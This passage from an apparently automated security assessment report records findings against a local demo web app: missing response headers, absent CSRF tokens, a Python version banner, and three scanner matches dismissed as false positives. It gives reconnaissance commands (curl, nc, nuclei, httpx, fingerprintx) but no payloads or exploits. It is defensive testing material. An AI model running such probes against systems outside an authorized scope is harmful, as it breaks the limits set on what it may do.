  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images: 0 images available); tests executed directly on the sandbox host against http://127.0.0.1:18080
  - Environment: network=loopback only to the single in-scope asset; no outbound network used

### fnd_cc5b1b7c - No security response headers on any endpoint of the web application

- Severity: low
- CVSS: 3.7
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-693
- OWASP: A05:2021
- Endpoint: http://127.0.0.1:18080/
- Assets: ast_82660a3b, ast_ee2c99b9, ast_556dc4cc
- Verified at: 2026-12-14 20:11:35
- Verified by: Nikola Proofix

#### Reproduction

1) curl -sS -D - -o out.html http://127.0.0.1:18080/  -> response headers contain only Server, Date, Content-Type, Content-Length. 2) Repeat for /healthz, /search?q=Welcome, /download?file=welcome.txt, /ping?host=127.0.0.1 and a 404 (/robots.txt) -> identical minimal header set. 3) Send an Origin header via raw socket (nc 127.0.0.1 18080, "GET / HTTP/1.1") -> still no Access-Control-Allow-Origin and no security headers. Expected: X-Content-Type-Options: nosniff, Content-Security-Policy, X-Frame-Options/frame-ancestors, Referrer-Policy, Permissions-Policy, HSTS where TLS applies. Observed: none.

#### Impact

Absence of X-Content-Type-Options permits MIME-sniffing of attacker-influenced responses (/search, /download return attacker-adjacent content types); absence of CSP/X-Frame-Options removes defense in depth against any HTML/script injection in the app (the app reflects input into HTML on /search and renders stored comments on /). Absence of Referrer-Policy and Permissions-Policy is a hygiene gap. Security impact is amplified by the lack of any compensating control at the application layer.

#### Remediation

Emit a baseline header set on every response: X-Content-Type-Options: nosniff; Content-Security-Policy with a restrictive default-src and frame-ancestors 'none'; Referrer-Policy: no-referrer; Permissions-Policy; and X-Frame-Options: DENY for legacy clients. Serve /download with an explicit Content-Disposition: attachment and a fixed safe content type.

#### Evidence

- ev_e9a8e3c1: Root response headers: only Server, Date, Content-Type, Content-Length
  - SHA-256: 32d138b3d7df79acf4aadca70337c06fa8884b95c7e0aedbf0472c9a30df5c9d
  - Size: 166 B
  - Command: curl -sS -D ./work/recon-threat/scans/root.headers.txt -o ./work/recon-threat/scans/root.body.txt http://127.0.0.1:18080/
- ev_768e7358: Origin-bearing request shows no CORS and no security headers
  - SHA-256: 0c29b60a2742673e7944b39204c4d5514341b192d7841a90b82c38893f31ae24
  - Size: 725 B
- ev_b5593426: Go reproduction test: TestMissingSecurityResponseHeaders (fnd_cc5b1b7c)
  - SHA-256: 208b6f0f89267b9258dbc6e871b38d1065717393928c9ab34b5bc143dbc43d02
  - Size: 3456 B
- ev_6b63c10b: Captured: header sets of 6 endpoints + raw Origin-bearing request (no ACAO)
  - SHA-256: 53d1bb6897a410eab929627612da2a49ddd89aedd58c1641ac536d21c0b9b524
  - Size: 5235 B
- ev_af48e099: Test run: fnd_cc5b1b7c missing-security-headers reproduction (exit 0)
  - SHA-256: 145bfd9dfed1f1d45fc1358a7061eecd637f53909a1cdbf992eb344100f61df1
  - Size: 1184 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_cc5b1b7c/...
  - Exit code: 0
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence

### fnd_1a794aa0 - State-changing POST forms (/comment, /login) have no anti-CSRF token and no session cookie

- Severity: low
- CVSS: 3.1
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-352
- OWASP: A01:2021
- Endpoint: http://127.0.0.1:18080/comment
- Assets: ast_4b8c338d, ast_00117abf, ast_82660a3b
- Verified at: 2026-12-14 20:11:31
- Verified by: Nikola Proofix

#### Preconditions

Victim's browser can reach the target origin, and the application (or a future version) holds state worth protecting.

#### Reproduction

1) curl -sS -o root.html http://127.0.0.1:18080/ and inspect the forms: <form method="post" action="/comment"> with only <input name="author"> and <textarea name="body">; <form method="post" action="/login"> with only username and password. Neither contains a hidden token/hidden input field. 2) GET /comment -> 404 and GET /login -> 404, so both routes are POST-only with no token-issuing GET step. 3) POST /login with username=&password= returns 200 "Invalid credentials." and no Set-Cookie, and no Origin/Referer validation error is produced.

#### Impact

A third-party site could trigger cross-origin POSTs to /comment (persisting attacker-chosen content rendered on the index page) and to /login (login CSRF). The absence of a token is compounded by the absence of an Origin/Referer check and of SameSite-scoped cookies. Impact is limited while the app holds no authenticated state.

#### Remediation

Issue a per-session synchronizer token (or double-submit cookie) and validate it on every state-changing POST; enforce Origin/Referer allowlisting server-side; set session cookies with SameSite=Lax or Strict, Secure and HttpOnly once a session exists.

#### Counterevidence

Reproducer verdict (verified as control-absence only; NOT an exploitable CSRF): (1) The absence is confirmed - both POST forms (/comment: author, body; /login: username, password) carry no hidden input and no csrf/xsrf/token/nonce field, GET /comment and GET /login return 404 (no token-issuing step), and ZERO Set-Cookie headers were observed on any response including the empty-credential POST /login. (2) Because the application is stateless and issues no session cookie or any other ambient credential, the classic CSRF impact (forcing a victim's browser to act with the victim's authenticated state) could NOT be demonstrated - there is no ambient authority to abuse and even login-CSRF would establish nothing. (3) No cross-site request was actually forged; this is a markup/header-level observation only. Conclusion: real defence-in-depth/hygiene gap, unproven exploitability; severity remains low and no severity change is claimed. POST /comment was never called (RoE: human declined data writes).

#### Evidence

- ev_94085023: POST forms for /comment and /login contain no anti-CSRF token field
  - SHA-256: 7ea5021730260dc1ce661f5bba2bf1632d82be5f781f4d9cf413abff8d3f4fe2
  - Size: 1188 B
  - Command: curl -sS -o ./work/recon-threat/scans/root.body.txt http://127.0.0.1:18080/
- ev_665b5ad7: Single empty-credential POST /login: 200 'Invalid credentials.', no Set-Cookie issued
  - SHA-256: 5672a47a588dd05b1106274ff919980f36f12019bdfd4ca0837bd6a6bca723f4
  - Size: 561 B
  - Command: curl -sS -i -X POST --data "username=&password=" http://127.0.0.1:18080/login
- ev_84599311: Go reproduction test: TestNoAntiCSRFTokenAndNoSessionCookie (fnd_1a794aa0)
  - SHA-256: e2826f05c267beee88f22c876fe4657ff1a7510e7cc57bfc59f6a2f34a538ee6
  - Size: 6883 B
- ev_4debc874: Captured: form field inventories (0 token fields, 0 hidden inputs) and 0 Set-Cookie headers
  - SHA-256: cb02255e6bad4a77ad6d3c928e5a3c84a647f6179072b57977a31fb01d0df24c
  - Size: 4307 B
- ev_f6b3d917: Test run: fnd_1a794aa0 anti-CSRF token / session-cookie absence reproduction (exit 0)
  - SHA-256: c4afe756594e240e0cf3507a6d9dab56690a8eceaf9325ada77b641a816932fb
  - Size: 1315 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_1a794aa0/...
  - Exit code: 0
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080

### fnd_acd439fc - Wappalyzer Technology Detection

- Severity: info
- CVSS: 0.0
- Status: false_positive
- Confidence: unverified
- Proof basis: static_unexecuted
- Endpoint: http://127.0.0.1:18080

#### Reproduction

Nuclei template "tech-detect" matched. Endpoint: http://127.0.0.1:18080 Matcher: python

#### Counterevidence

Reproducer verdict: FALSE POSITIVE as a vulnerability finding - technology fingerprinting is reconnaissance, not a vulnerability. Re-verified: GET / returns Server: exocomp-demo-webapp/1.0 Python/3.12.13, so the nuclei/Wappalyzer "python" matcher is accurate. However the template asserts no exploitability and the entry has CVSS 0.0 with no CWE/OWASP mapping. The one security-relevant consequence - disclosure of the exact interpreter patch version - is already covered and verified under fnd_0daf548e, and no CVE can be mapped to this custom build (facts fct_2e5c5695 and fct_9430186a). Recommendation: keep the stack fingerprint as recon context and drop this finding from the vulnerability report. No severity change is claimed.

#### Evidence

- ev_ba8168c9: Nuclei request
  - SHA-256: 1ee496f63f473e2d66054502fadfd3d1f215112eeac451ea1ca720a0e49d1201
  - Size: 225 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_062f9920: Nuclei response
  - SHA-256: b64e96c61202e913d5e1b3c4d21caec010021d679bc795ecc7fa77c9eba41625
  - Size: 1372 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_7b9b4ffd: Go reproduction test: TestNucleiTechDetectPythonMatch (fnd_acd439fc)
  - SHA-256: b2b845bf438d75736d41b476b7f88c125b5d163dc5e966ce8275158586da5f5f
  - Size: 2280 B
- ev_7c043392: Captured: GET / Server banner reproducing the nuclei tech-detect "python" match
  - SHA-256: 8cbe212827b241cdc37b4e66c1f3ad855c7ede17906a8ed9f9aaae50c6f7f176
  - Size: 1821 B
- ev_d86803aa: Test run: fnd_acd439fc nuclei tech-detect re-check (exit 0)
  - SHA-256: 7b1f8498c6147bccef3f6e6ffd0c323926da0121026f538512b7260fca44c675
  - Size: 904 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_acd439fc/...
  - Exit code: 0
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
  - Environment: GO_BIN=go1.27.4 linux/amd64

### fnd_4596e0e1 - Form Detection

- Severity: info
- CVSS: 0.0
- Status: false_positive
- Confidence: unverified
- Proof basis: static_unexecuted
- Endpoint: http://127.0.0.1:18080

#### Reproduction

Nuclei template "form-detection" matched. Endpoint: http://127.0.0.1:18080

#### Impact

A template to detect HTML Forms in page response.

#### Counterevidence

Reproducer verdict: FALSE POSITIVE as a vulnerability finding - reconnaissance output only. Re-verified: GET / contains exactly two HTML forms (<form method="post" action="/comment"> with fields author,body and <form method="post" action="/login"> with fields username,password), so the nuclei template match itself is accurate. But the template only asserts the PRESENCE of HTML forms; it makes no claim about their safety and the entry has CVSS 0.0 with no CWE/OWASP mapping - it is scanner recon data, not a vulnerability. The security-relevant properties of these forms are already tracked and verified elsewhere: missing anti-CSRF token / no session cookie (fnd_1a794aa0, verified) and cleartext credential submission (fnd_35d21755, verified). Recommendation: keep the form inventory as recon notes and drop this finding from the vulnerability report. No severity change is claimed.

#### Evidence

- ev_bce1765d: Nuclei request
  - SHA-256: 6b20f905d7cd6b2a9c256ad852f14b13261e9fa6714c0f8b5982ca14e4cee9b7
  - Size: 227 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_baabc6ae: Nuclei response
  - SHA-256: ffac7d447b3cdc3cf7d235eb590f0c493f49adf51a833de537aad5c058261139
  - Size: 1372 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_02411de7: Go reproduction test: TestNucleiFormDetectionMatch (fnd_4596e0e1)
  - SHA-256: 78b56611491322d177dbdaa4fbf718b97b0f214bdec4e13e4faa3e19f2e09628
  - Size: 2274 B
- ev_47a2a59a: Captured: GET / form tags (reproducing the nuclei form-detection match)
  - SHA-256: db8710510271a5d0a140102d5edc788b465ae46d995f2d362dcef92f5192ad8c
  - Size: 1790 B
- ev_17b7ea34: Test run: fnd_4596e0e1 nuclei form-detection re-check (exit 0)
  - SHA-256: fca11da1899d991c10d3195113124db237cf15aa2a4c8e71d09624901b206bfe
  - Size: 1038 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_4596e0e1/...
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)

### fnd_06406b81 - HTTP Missing Security Headers

- Severity: info
- CVSS: 0.0
- Status: false_positive
- Confidence: unverified
- Proof basis: static_unexecuted
- CWE: cwe-693
- Endpoint: http://127.0.0.1:18080

#### Reproduction

Nuclei template "http-missing-security-headers" matched. Endpoint: http://127.0.0.1:18080 Matcher: strict-transport-security

#### Impact

This template searches for missing HTTP security headers. The impact of these missing headers can vary.

#### Counterevidence

Reproducer verdict: FALSE POSITIVE as a vulnerability finding (scanner info duplicate), while the underlying observation is accurate. Re-verified: GET / on 127.0.0.1:18080 returns only Content-Length, Content-Type, Date and Server - no Strict-Transport-Security (nuclei's matcher). However: (1) the matched control is INAPPLICABLE - the service has NO TLS listener at all (TLS handshake fails with "tls: first record does not look like a TLS handshake", see verified fnd_35d21755), and HSTS is only meaningful on HTTPS responses; (2) the substantive header gaps (X-Content-Type-Options, Content-Security-Policy, X-Frame-Options, Referrer-Policy, Permissions-Policy) are already covered and verified under fnd_cc5b1b7c; (3) this entry is a raw nuclei info-severity template match with CVSS 0.0 and no CWE/OWASP mapping - it adds no information and asserts no exploitability. Recommendation: keep fnd_cc5b1b7c as the single reportable missing-headers finding and drop this entry. No severity change is claimed.

#### Evidence

- ev_c11f3847: Nuclei request
  - SHA-256: a8c74328eae329c389aa7498e4cf11386dd103557b9da8289a8b97908da5d572
  - Size: 186 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_8d442fea: Nuclei response
  - SHA-256: 01008dd1671ae106070f919885960985d8f1a27a4c858da15e5509813043436e
  - Size: 1372 B
  - Command: nuclei -u http://127.0.0.1:18080 -jsonl -o ./scans/nuclei_recon.jsonl -severity info,low -etags intrusive,dos,fuzz,brute-force,headless -rl 10 -c 5 -timeout 10 -stats=false -nc
- ev_370222f4: Go reproduction test: TestNucleiMissingSecurityHeadersMatch (fnd_06406b81)
  - SHA-256: e7d65c9b4e7e80826be7e59ed772b1a36b0e239979d222e4d5271d0ff044f1c3
  - Size: 3188 B
- ev_4fd8ab1e: Captured: GET / header set confirming the nuclei HSTS matcher (and the verdict analysis)
  - SHA-256: 9560b43b2bf39e209bc6cd6b9579fc35c4fd59dfb04988114cff7425847743cb
  - Size: 2033 B
- ev_19b1d7aa: Test run: fnd_06406b81 nuclei HSTS matcher re-check (exit 0)
  - SHA-256: 82d2bfd9e9d1e1d0c1b7a6a68382fa3e7e385ff46aaa8aabcbfacf2f4bcc1a5d
  - Size: 1266 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_06406b81/...
  - Exit code: 0
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence

### fnd_0daf548e - Server banner and stdlib error pages disclose exact Python interpreter version

- Severity: info
- CVSS: 2.6
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-200
- OWASP: A05:2021
- Endpoint: http://127.0.0.1:18080/
- Assets: ast_ee2c99b9, ast_cab75a92, ast_556dc4cc
- Verified at: 2026-12-14 20:11:40
- Verified by: Nikola Proofix

#### Reproduction

1) curl -sS -D - -o /dev/null-style: use any sandbox path, e.g. curl -sS -D - -o out.txt http://127.0.0.1:18080/ -> "Server: exocomp-demo-webapp/1.0 Python/3.12.13". 2) httpx -u http://127.0.0.1:18080 -j -td -> tech: ["Python:3.12.13"]. 3) fingerprintx -t 127.0.0.1:18080 --json -> {"protocol":"http","tls":false,"version":"exocomp-demo-webapp/1.0 Python/3.12.13","technologies":["Python:3.12.13"],"cpes":["cpe:2.3:a:python:python:*:*:*:*:*:*:*:*"]}. 4) curl -I http://127.0.0.1:18080/ -> 501 page from the stdlib error handler; sending a malformed request line over raw nc returns a 400 page echoing the raw request text.

#### Impact

Exact interpreter version (Python 3.12.13) and the fact that the server is stdlib http.server are disclosed to any unauthenticated client, removing the attacker's need for version discovery and enabling targeted selection of 3.12.x stdlib vulnerabilities. Malformed requests additionally reflect the parser's raw error text back to the client.

#### Remediation

Set an explicit generic Server header (or suppress it) that omits the interpreter and patch version, e.g. "Server: webapp", and replace stdlib send_error pages with static, non-reflective error responses. pin the interpreter to a patched 3.12.x release and track it.

#### Evidence

- ev_e806ba50: fingerprintx: Python 3.12.13 with CPE, tls=false, protocol=http
  - SHA-256: f25c603d06eaf35bbeb180010ee0a973e8c7da940f162c36e5a51e58b54121d8
  - Size: 447 B
  - Command: fingerprintx -t 127.0.0.1:18080 --json -o ./work/recon-threat/scans/fingerprintx-18080.jsonl -w 4000
- ev_40f2746c: httpx fingerprint: webserver banner and tech-detect Python:3.12.13
  - SHA-256: 68fd57f4e34a378c36324e3a1ec80329ddccedee7a362bb67f323cf167b0e9af
  - Size: 831 B
  - Command: httpx -u http://127.0.0.1:18080 -j -o ./work/recon-threat/scans/httpx-fingerprint.jsonl -sc -title -td -server -method -irh -tls-grab -favicon -hash sha256 -silent
- ev_f8996ec8: Go reproduction test: TestPythonVersionDisclosure (fnd_0daf548e)
  - SHA-256: c241fd2d26e10fbc7d69cf2a2a07706cc495a89210b4842d551fe12fbd4cb9bf
  - Size: 3964 B
- ev_4303c4c1: Captured: Server banner on 6 endpoints, stdlib 501 (HEAD) and 400 (malformed) error pages
  - SHA-256: 07b3e1608e658bcd9545af8ac3e38085ee4d6223c22461dbd3653a4832e08af6
  - Size: 4288 B
- ev_bc23b0c2: Test run: fnd_0daf548e Python version disclosure reproduction (exit 0)
  - SHA-256: 13e023680a4f6ab0cd9b90d857572068a9999455698243d29657611cbdfd616f
  - Size: 1008 B
  - Command: go -C ./work/repro-1 test -v -count=1 ./findings/fnd_0daf548e/...
  - Exit code: 0
  - Environment: GO_BIN=go1.27.4 linux/amd64
  - Environment: REPRO_EVIDENCE_DIR=./work/repro-1/evidence
  - Environment: REPRO_TARGET_URL=http://127.0.0.1:18080
  - Environment: container=none (containers.Images returned 0 images; tests executed directly in the sandbox host against 127.0.0.1:18080)

